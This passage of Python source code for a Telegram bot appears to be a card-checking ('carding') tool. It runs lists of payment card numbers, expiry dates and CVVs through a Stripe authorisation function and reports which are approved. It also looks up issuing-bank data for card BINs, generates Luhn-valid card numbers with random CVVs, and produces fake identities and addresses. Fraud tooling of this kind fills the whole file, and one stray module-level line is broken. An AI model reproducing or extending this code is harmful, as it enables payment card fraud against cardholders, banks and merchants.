		bot.edit_message_text(chat_id=call.message.chat.id,message_id=call.message.message_id,text= "- Please Wait Processing Your File ..")
		try:
			if not os.path.exists(cooo):
			 	bot.send_message(call.message.chat.id, f"Erorr File: {cooo}")
			 	return
			with open(cooo, 'r') as file:
				lino = file.readlines()
				if not lino:
					bot.send_message(call.message.chat.id, f"The File Is Empty {cooo}")
					return
				total = len(lino)
				try:
					stopuser[f'{id}']['status'] = 'start'
				except:
					stopuser[f'{id}'] = {
				'status': 'start'
			}
				for cc in lino:

					if stopuser[f'{id}']['status'] == 'stop':
						bot.edit_message_text(chat_id=call.chat.id, message_id=ko, text=f"""𝙏𝙝𝙚 𝙄𝙣𝙨𝙥𝙚𝙘𝙩𝙞𝙤𝙣 𝙒𝙖𝙨 𝘾𝙤𝙢𝙥𝙡𝙚𝙩𝙚𝙙 𝘽𝙮 𝙎𝙩𝙧𝙞𝙥𝙚_𝘼𝙪𝙩𝙝 🥳
    
𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿: {Erorr1}
𝘿𝙀𝘾𝙇𝙄𝙉𝙀𝘿: {basl}
𝙏𝙊𝙏𝘼𝙇: {Erorr1 + basl}
𝘿𝙀𝙑: @X262M""")
						return
					
					
					try:
						start_time = time.time()
						last = str(Paymnt(cc))
					except Exception as e:
						print(e)
						last = f'Erorr - {e}'
					if 'risk' in last:
						last='risk'
					elif 'Duplicate' in last:
						last='live'
					mes = types.InlineKeyboardMarkup(row_width=1)
					cm1 = types.InlineKeyboardButton(f"• {cc} •", callback_data='u8')
					status = types.InlineKeyboardButton(f"• 𝙎𝙏𝘼𝙏𝙐𝙎 ➜ {last} •", callback_data='u8')
					cm3 = types.InlineKeyboardButton(f"• 𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿 ✅ ➜ [ {Erorr1} ] •", callback_data='x')
					cm4 = types.InlineKeyboardButton(f"• 𝘿𝙀𝘾𝙇𝙄𝙉𝙀𝘿 ❌ ➜ [ {basl} ] •", callback_data='x')
					cm5 = types.InlineKeyboardButton(f"• 𝙏𝙊𝙏𝘼𝙇 👻 ➜ [ {total} ] •", callback_data='x')
					stop=types.InlineKeyboardButton(f"[ 𝙎𝙏𝙊𝙋 ]", callback_data='stop')
					mes.add(cm1,status,cm3, cm4,cm5,stop)
					end_time = time.time()
					execution_time = end_time - start_time
					bot.edit_message_text(chat_id=call.message.chat.id, 
					  message_id=call.message.message_id, 
					  text=f''' 𝙂𝙖𝙩𝙚𝙬𝙖𝙮 - {gate}
𝙏𝙄𝙈𝙀 𝘾𝙃𝙀𝙆 - {execution_time:.2f}''', reply_markup=mes)
					
					n = cc.split("|")[0]
					mm = cc.split("|")[1]
					yy = cc.split("|")[2]
					cvc = cc.split("|")[3].strip()
					
					cc = n+'|'+mm+'|'+yy+'|'+cvc
					
					msg=  f'''<strong>#Stripe_Auth 🔥
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B">ϟ</a>] 𝐂𝐚𝐫𝐝: <code>{cc}</code>
[<a href="https://t.me/B">ϟ</a>] 𝐒𝐭𝐚𝐭𝐮𝐬: <code>{'Approved Auth! ✅' if 'Approved' in last else 'DECLINED! ❌'}</code>
[<a href="https://t.me/B">ϟ</a>] 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{last}</code>
- - - - - - - - - - - - - - - - - - - - - - -
{str(dato(cc[:6]))}
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B">⌥</a>] 𝐓𝐢𝐦𝐞: <code>{execution_time:.2f}'s</code>
[<a href="https://t.me/B">⌥</a>] 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐛𝐲: <a href='tg://user?id=7999110273'>Ali Check</a>
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B">⌤</a>] 𝐃𝐞𝐯 𝐛𝐲: <a href='tg://user?id=6052713305'>Alilwe</a> - 🍀</strong>'''

					if "Approved" in last:
						Erorr1 +=1
						bot.send_message(call.from_user.id, msg)
					else:
						basl += 1
					time.sleep(8)
		except Exception as e:
			print(e)
		stopuser[f'{id}']['status'] = 'start'
		bot.edit_message_text(chat_id=call.message.chat.id, 
					  message_id=call.message.message_id, 
					  text=f"""𝙏𝙝𝙚 𝙄𝙣𝙨𝙥𝙚𝙘𝙩𝙞𝙤𝙣 𝙒𝙖𝙨 𝙎𝙏𝙊𝙋 𝘽𝙮 𝙎𝙩𝙧𝙞𝙥𝙚_𝘼𝙪𝙩𝙝 🥳

𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿: {Erorr1}
𝘿𝙀𝘾𝙇𝙄𝙉𝙀𝘿: {basl}
𝙏𝙊𝙏𝘼𝙇: {Erorr1 + basl}
𝘿𝙀𝙑: @X262M""")
		with running_jobs_lock:
			running_jobs[id] = False
	my_thread = threading.Thread(target=my_function)
	my_thread.start()	


def dato(zh):
	try:
		api_url = requests.get("https://bins.antipublic.cc/bins/"+zh).json()
		brand=api_url["brand"]
		card_type=api_url["type"]
		try:
			level=api_url["level"]
		except:
			level='UNKNIW'
		bank=api_url["bank"]
		country_name=api_url["country_name"]
		country_flag=api_url["country_flag"]
		mn = f'''[<a href="https://t.me/l">ϟ</a>] 𝐁𝐢𝐧: <code>{brand} - {card_type} - {level}</code>
[<a href="https://t.me/l">ϟ</a>] 𝐁𝐚𝐧𝐤: <code>{bank} - {country_flag}</code>
[<a href="https://t.me/l">ϟ</a>] 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: <code>{country_name} [ {country_flag} ]</code>'''
		return mn
	except Exception as e:
		print(e)
		return 'No info'
		






@bot.message_handler(func=lambda message: message.text.lower().startswith('.bin') or message.text.lower().startswith('/bin'))
def resgpond_to_vhk(message):
	with open("blockusers.txt", "r") as file:
		blocked = file.read().splitlines()
	if str(message.from_user.id) in blocked:
		bot.send_message(message.chat.id, 'The admin has blocked you due to your negative behavior. ')
		return 
	cc = message.text.replace('.bin ', '').replace('/bin ', '')
	bot.reply_to(message,f'''<b>	
𝐕𝐚𝐥𝐢𝐝 𝐁𝐈𝐍 ✅	
ϟ - BIN -></b> <code>{cc}</code>
<b>{str(dato(cc[:6]))}</b>''')										
												

def generate_credit_card(message, bot, ko):
    try:
        # البحث عن رقم البطاقة والبيانات الأخرى في الرسالة
        match = re.search(r'(\d{6,16})\D*(\d{1,2}|xx)?\D*(\d{2,4}|xx)?\D*(\d{3,4}|xxx)?', message.text)
        if match:
            card_number = match.group(1)
            
            # التحقق من صحة BIN
            if len(card_number) < 6 or card_number[0] not in ['4', '5', '3', '6']:
                bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text='''<b>BIN not recognized. Please enter a valid BIN ❌</b>''', parse_mode="HTML")
                return

            bin = card_number[:6]
            response_message = ""

            # توليد 10 بطاقات ائتمان
            for _ in range(10):
                month = int(match.group(2)) if match.group(2) and match.group(2) != 'xx' else random.randint(1, 12)
                year = int(match.group(3)) if match.group(3) and match.group(3) != 'xx' else random.randint(2025, 2029)

                # تحديد طول الـ CVV بناءً على نوع البطاقة
                if card_number[:1] == "3":
                    cvv = int(match.group(4)) if match.group(4) and match.group(4) != 'xxx' else random.randint(1000, 9999)
                else:
                    cvv = int(match.group(4)) if match.group(4) and match.group(4) != 'xxx' else random.randint(100, 999)

                # توليد بطاقة ائتمان مع الشهر، السنة، والـ CVV
                credit_card_info = generate_credit_card_info(card_number, month, year, cvv)
                response_message += f"<code>{credit_card_info}</code>\n"

            # جلب معلومات الـ BIN
            try:
                data = requests.get(f'https://bins.antipublic.cc/bins/{bin}').json()
                brand = data.get('brand', 'Unknown')
                card_type = data.get('type', 'Unknown')
                country = data.get('country_name', 'Unknown')
                country_flag = data.get('country_flag', 'Unknown')
                bank = data.get('bank', 'Unknown')
            except:
                brand = 'Unknown'
                card_type = 'Unknown'
                country = 'Unknown'
                country_flag = 'Unknown'
                bank = 'Unknown'

            # إرسال النتيجة إلى المستخدم
            bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text=f"𝐁𝐈𝐍 ➜  {bin}\n\n{response_message}\n𝐁𝐈𝐍 𝐈𝐧𝐟𝐨 ➜ {brand} - {card_type}\n𝐁𝐚𝐧𝐤 ➜  {bank}\n𝐂𝐨𝐮𝐧𝐭𝐫𝐲 ➜ {country} - {country_flag}", parse_mode="HTML")
        else:
            # في حالة الإدخال غير الصحيح
            bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text='''<b>Invalid input. Please provide a BIN (Bank Identification Number) that is at least 6 digits but not exceeding 16 digits. 
Example: <code>/gen 412236xxxx |xx|2023|xxx</code></b>''', parse_mode="HTML")
    
    except IndexError:
        # معالجة الخطأ إذا كانت القائمة فارغة أو بها مشكلة
        bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text="<b>BIN not recognized. Please enter a valid BIN ❌</b>")
    
    except Exception as e:
        # معالجة أي أخطاء غير متوقعة
        bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text=f"An error occurred: {str(e)}")

def generate_credit_card_info(card_number, expiry_month, expiry_year, cvv):
    generated_num = str(card_number)
    if card_number[:1] == "5" or card_number[:1] == "4" or card_number[:1] == "6":
        while len(generated_num) < 15:
            generated_num += str(random.randint(0, 9))
        check_digit = generate_check_digit(generated_num)
        credit_card_number = generated_num + str(check_digit)
        return f"{credit_card_number}|{str(expiry_month).zfill(2)}|{str(expiry_year)[-2:]}|{cvv}"
    elif card_number[:1] == "3":
        while len(generated_num) < 14:
            generated_num += str(random.randint(0, 9))
        check_digit = generate_check_digit(generated_num)
        credit_card_number = generated_num + str(check_digit)
        return f"{credit_card_number}|{str(expiry_month).zfill(2)}|{str(expiry_year)[-2:]}|{cvv}"

def generate_check_digit(num):
    num_list = [int(x) for x in num]
    for i in range(len(num_list) - 1, -1, -2):
        num_list[i] *= 2
        if num_list[i] > 9:
            num_list[i] -= 9
    return (10 - sum(num_list) % 10) % 10

def luhn_checksum(card_number):
    digits = [int(x) for x in card_number]
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    checksum = sum(odd_digits)
    for digit in even_digits:
        checksum += sum(divmod(digit * 2, 10))
    return checksum % 10

@bot.message_handler(func=lambda message: message.text.lower().startswith('.gen') or message.text.lower().startswith('/gen'))
def respond_to_vbv(message):
	with open("blockusers.txt", "r") as file:
		blocked = file.read().splitlines()
	if str(message.from_user.id) in blocked:
		bot.send_message(message.chat.id, 'The admin has blocked you due to your negative behavior. ')
		return
	try:
		id=message.chat.id
		member = bot.get_chat_member(user_canal, id)
		if member.status == 'left':
			markup = types.InlineKeyboardMarkup()
			btn = types.InlineKeyboardButton('Channel The Bot', url='t.me/arr_cr')
			markup.add(btn)
			bot.send_message(id, text="Join the channel to continue.", reply_markup=markup)
			return
	except Exception as e:
		bot.send_message(message.chat.id, f"Error checking channel membership:\n{e}")
	ko = (bot.reply_to(message, "<b>Generating cards...⌛</b>",parse_mode="HTML").message_id)
	generate_credit_card(message,bot,ko)
            # طلب معلومات الـ BIN من API
data = requests.get(f'https://bins.antipublic.cc/bins/{bin}').json()																																																				
				
@bot.message_handler(func=lambda message: message.text.lower().startswith('.fake') or message.text.lower().startswith('/fake'))
def respond_to_vbv(message):
	def my_function():
		with open("blockusers.txt", "r") as file:
			blocked = file.read().splitlines()
		if str(message.from_user.id) in blocked:
			bot.send_message(message.chat.id, 'The admin has blocked you due to your negative behavior. ')
			return 
		try:
			id=message.chat.id
			member = bot.get_chat_member(user_canal, id)
			if member.status == 'left':
				markup = types.InlineKeyboardMarkup()
				btn = types.InlineKeyboardButton('Channel The Bot', url='t.me/arr_cr')
				markup.add(btn)
				bot.send_message(id, text="Join the channel to continue.", reply_markup=markup)
				return
		except Exception as e:
			bot.send_message(message.chat.id, f"Error checking channel membership:\n{e}")
		try:
			try:
				u=message.text.split('fake ')[1]
			except:
				u='US'
			parsed_data = requests.get(f'https://randomuser.me/api/?nat={u}').json()
			results = parsed_data['results']
			result = results[0]
			name = f"{result['name']['title']} {result['name']['first']} {result['name']['last']}"
			street_number = result['location']['street']['number']
			street_name = result['location']['street']['name']
			city = result['location']['city']
			state = result['location']['state']
			country = result['location']['country']
			postcode = result['location']['postcode']
			fake = Faker()
			phone = fake.phone_number()
			email = fake.email()
			formatted_address = f"""{country} Address Generator

[<a href="https://t.me/l">ϟ</a>] 𝗙𝘂𝗹𝗹 𝗡𝗮𝗺𝗲: <code>{name}</code>
[<a href="https://t.me/l">ϟ</a>] 𝗖𝗶𝘁𝗶𝘆 𝗧𝗼𝘄𝗻 𝗩𝗶𝗹𝗹𝗮𝗴𝗲: <code>{city}</code>
[<a href="https://t.me/l">ϟ</a>] 𝗦𝘁𝗮𝘁𝗲/𝗣𝗿𝗼𝘃𝗶𝗻𝗰𝗲/𝗥𝗲𝗴𝗶𝗼𝗻: <code>{state}</code>
[<a href="https://t.me/l">ϟ</a>] 𝗣𝗼𝘀𝘁𝗮𝗹 𝗖𝗼𝗱𝗲: <code>{postcode}</code>
[<a href="https://t.me/l">ϟ</a>] 𝗦𝘁𝗿𝗲𝗲𝘁 𝗔𝗱𝗱𝗿𝗲𝘀𝘀:  <code>{street_number} {street_name}</code>
[<a href="https://t.me/l">ϟ</a>] 𝗣𝗵𝗼𝗻𝗲 𝗡𝘂𝗺𝗯𝗲𝗿: <code>{phone}</code>
[<a href="https://t.me/l">ϟ</a>] 𝗖𝗼𝘂𝗻𝘁𝗿𝘆: <code>{country}</code>
[<a href="https://t.me/l">ϟ</a>] 𝗧𝗲𝗺𝗽𝗼𝗿𝗮𝗿𝘆 𝗘𝗺𝗮𝗶𝗹: <code>{email}</code>
			"""
			bot.reply_to(message, formatted_address,parse_mode="HTML")
		except:
			bot.reply_to(message, "Country code not found or not available.")
	my_thread = threading.Thread(target=my_function)
	my_thread.start()
def gen(bin):
	remaining_digits = 16 - len(bin)
	card_number = bin + ''.join([str(random.randint(0, 9)) for _ in range(remaining_digits - 1)])
	digits = [int(digit) for digit in card_number]
	for i in range(len(digits)):
		if i % 2 == 0:
			digits[i] *= 2
			if digits[i] > 9:
				digits[i] -= 9
	
	checksum = sum(digits)
	checksum %= 10
	checksum = 10 - checksum
	if checksum == 10:
		checksum = 0
	card_number += str(checksum)
	return card_number
@bot.message_handler(commands=["oq"])
def start(message):
 id=message.from_user.id
 tm=''
 if admin == (id):
  pass
 else:
  return
 me = 0
 msg=message.text.split('/oq')[1]
 try:
  with open('data.json') as f:
   data = json.load(f)
  bot.reply_to(message, 'Broadcasting...')
  for key, value in data.items():
   if key in tm:
    continue
   try:
    tm+=key+'\n'
    bot.send_message(key, msg)
    time.sleep(0.5)
    me+=1
   except Exception as e:
    print('ERROR : ',e)
  bot.reply_to(message, f'The message has been successfully sent to {me} user ✅')
 except Exception as e:
  bot.reply_to(message, 'Failed, something is wrong...❌')
  print('ERROR 2: ',e)


@bot.message_handler(commands=['block'])
def block_bin(message):
    BLOCKLIST_FILE = 'blockbin.txt'
    if str(message.from_user.id) not in admins:
        bot.reply_to(message, "You do not have permission to use this command.")
        return


    try:
        bin_to_block = message.text.split()[1]
        if not re.fullmatch(r"\d{6}", bin_to_block):
            bot.reply_to(message, "Please enter a valid 6-digit BIN. Example: /block 421689")
            return
    except IndexError:
        bot.reply_to(message, "Please enter a BIN to block. Example: /block 421689")
        return

    with open(BLOCKLIST_FILE, 'a') as file:
        file.write(f"{bin_to_block}\n")

    bot.reply_to(message, f"BIN {bin_to_block} has been added to the blocklist.")


@bot.message_handler(commands=['unblock'])
def unblock_bin(message):
    BLOCKLIST_FILE = 'blockbin.txt'
    if str(message.from_user.id) not in admins:
        bot.reply_to(message, "You do not have permission to use this command.")
        return


    try:
        bin_to_unblock = message.text.split()[1]
        if not re.fullmatch(r"\d{6}", bin_to_unblock):
            bot.reply_to(message, "Please enter a valid 6-digit BIN. Example: /unblock 421689")
            return
    except IndexError:
        bot.reply_to(message, "Please enter a BIN to unblock. Example: /unblock 421689")
        return

    try:
        with open(BLOCKLIST_FILE, 'r') as file:
            lines = file.readlines()

        with open(BLOCKLIST_FILE, 'w') as file:
            removed = False
            for line in lines:
                if line.strip() != bin_to_unblock:
                    file.write(line)
                else:
                    removed = True

        if removed:
            bot.reply_to(message, f"BIN {bin_to_unblock} has been removed from the blocklist.")
        else:
            bot.reply_to(message, f"BIN {bin_to_unblock} was not found in the blocklist.")

    except FileNotFoundError:
        bot.reply_to(message, "The blocklist file does not exist.")
        
        
        
        

@bot.message_handler(commands=['block2'])
def block_user(message):
    BLOCKLIST_FILE = 'blockusers.txt'
    if str(message.from_user.id) not in admins:
        bot.reply_to(message, "You do not have permission to use this command.")
        return

    try:
        user_id_to_block = message.text.split()[1]
        if not user_id_to_block.isdigit():
            bot.reply_to(message, "Please enter a valid numeric User ID. Example: /block2 123456789")
            return
    except IndexError:
        bot.reply_to(message, "Please enter a User ID to block. Example: /block2 123456789")
        return

    with open(BLOCKLIST_FILE, 'a') as file:
        file.write(f"{user_id_to_block}\n")

    bot.reply_to(message, f"User ID {user_id_to_block} has been added to the blocklist.")



@bot.message_handler(commands=['unblock2'])
def unblock_user(message):
    BLOCKLIST_FILE = 'blockusers.txt'
    if str(message.from_user.id) not in admins:
        bot.reply_to(message, "You do not have permission to use this command.")
        return

    try:
        user_id_to_unblock = message.text.split()[1]
        if not user_id_to_unblock.isdigit():
            bot.reply_to(message, "Please enter a valid numeric User ID. Example: /unblock2 123456789")
            return
    except IndexError:
        bot.reply_to(message, "Please enter a User ID to unblock. Example: /unblock2 123456789")
        return

    try:
        with open(BLOCKLIST_FILE, 'r') as file:
            lines = file.readlines()

        with open(BLOCKLIST_FILE, 'w') as file:
            removed = False
            for line in lines:
                if line.strip() != user_id_to_unblock:
                    file.write(line)
                else:
                    removed = True

        if removed:
            bot.reply_to(message, f"User ID {user_id_to_unblock} has been removed from the blocklist.")
        else:
            bot.reply_to(message, f"User ID {user_id_to_unblock} was not found in the blocklist.")

    except FileNotFoundError:
        bot.reply_to(message, "The blocklist file does not exist.")
        
        
        
        
        
        



@bot.message_handler(commands=['admin'])
def admin_menu(message):
    id = message.chat.id
    if id == admin:
    	alyy = types.InlineKeyboardMarkup(row_width=1)
    	art = types.InlineKeyboardButton("Order", callback_data= 'oorrtt2')
    	alyy.add(art)
    	Yrr = '[<a href="https://t.me/l">ϟ</a>] Welcome, Admin, To The Command Panel.'
    	video_url = 'https://t.me/C0CCOCOvjk/4' 
    	bot.send_video(message.chat.id, video_url, caption=Yrr,parse_mode='HTML', reply_markup=alyy)
    else:
    	bot.send_message(message.chat.id,'You Not Admin ')
    	

@bot.callback_query_handler(func=lambda call: call.data == 'oorrtt2')
def oorrte(call):
	mmrk = types.InlineKeyboardMarkup(row_width=1)
	hhgg= types.InlineKeyboardButton("Back", callback_data= 'start3107')
	mmrk.add(hhgg)
	YTT222 = '''This Is My Admin Cmds.

Massege All ✅ >> /oq
Block Bin ✅ >> /block
Unblock Bin ✅ >> /unblock
Block ID ✅ >> /block2
Unblock ID ✅ >> /unblock2
'''
	bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=YTT222,parse_mode='HTML', reply_markup=mmrk)


@bot.callback_query_handler(func=lambda call: call.data == "start3107")
def admin_menuij(call):
    id = call.message.chat.id
    if id == admin:
    	alyy = types.InlineKeyboardMarkup(row_width=1)
    	art = types.InlineKeyboardButton("Order", callback_data= 'oorrtt2')
    	alyy.add(art)
    	Yrr = '[<a href="https://t.me/l">ϟ</a>] Welcome, Admin, To The Command Panel.'
    	bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=Yrr, parse_mode='HTML', reply_markup=alyy)
    else:
    	bot.send_message(call.message.chat.id,'You Not Admin ')


@bot.callback_query_handler(func=lambda call: call.data == 'stop')
def menu_callback(call):
	id=call.from_user.id
	stopuser[f'{id}']['status'] = 'stop'
print('- Bot was run ..')
while True:
    try:
        bot.infinity_polling(none_stop=True)
    except Exception as e:
        print(f'- Was error : {e}')
        time.sleep(5)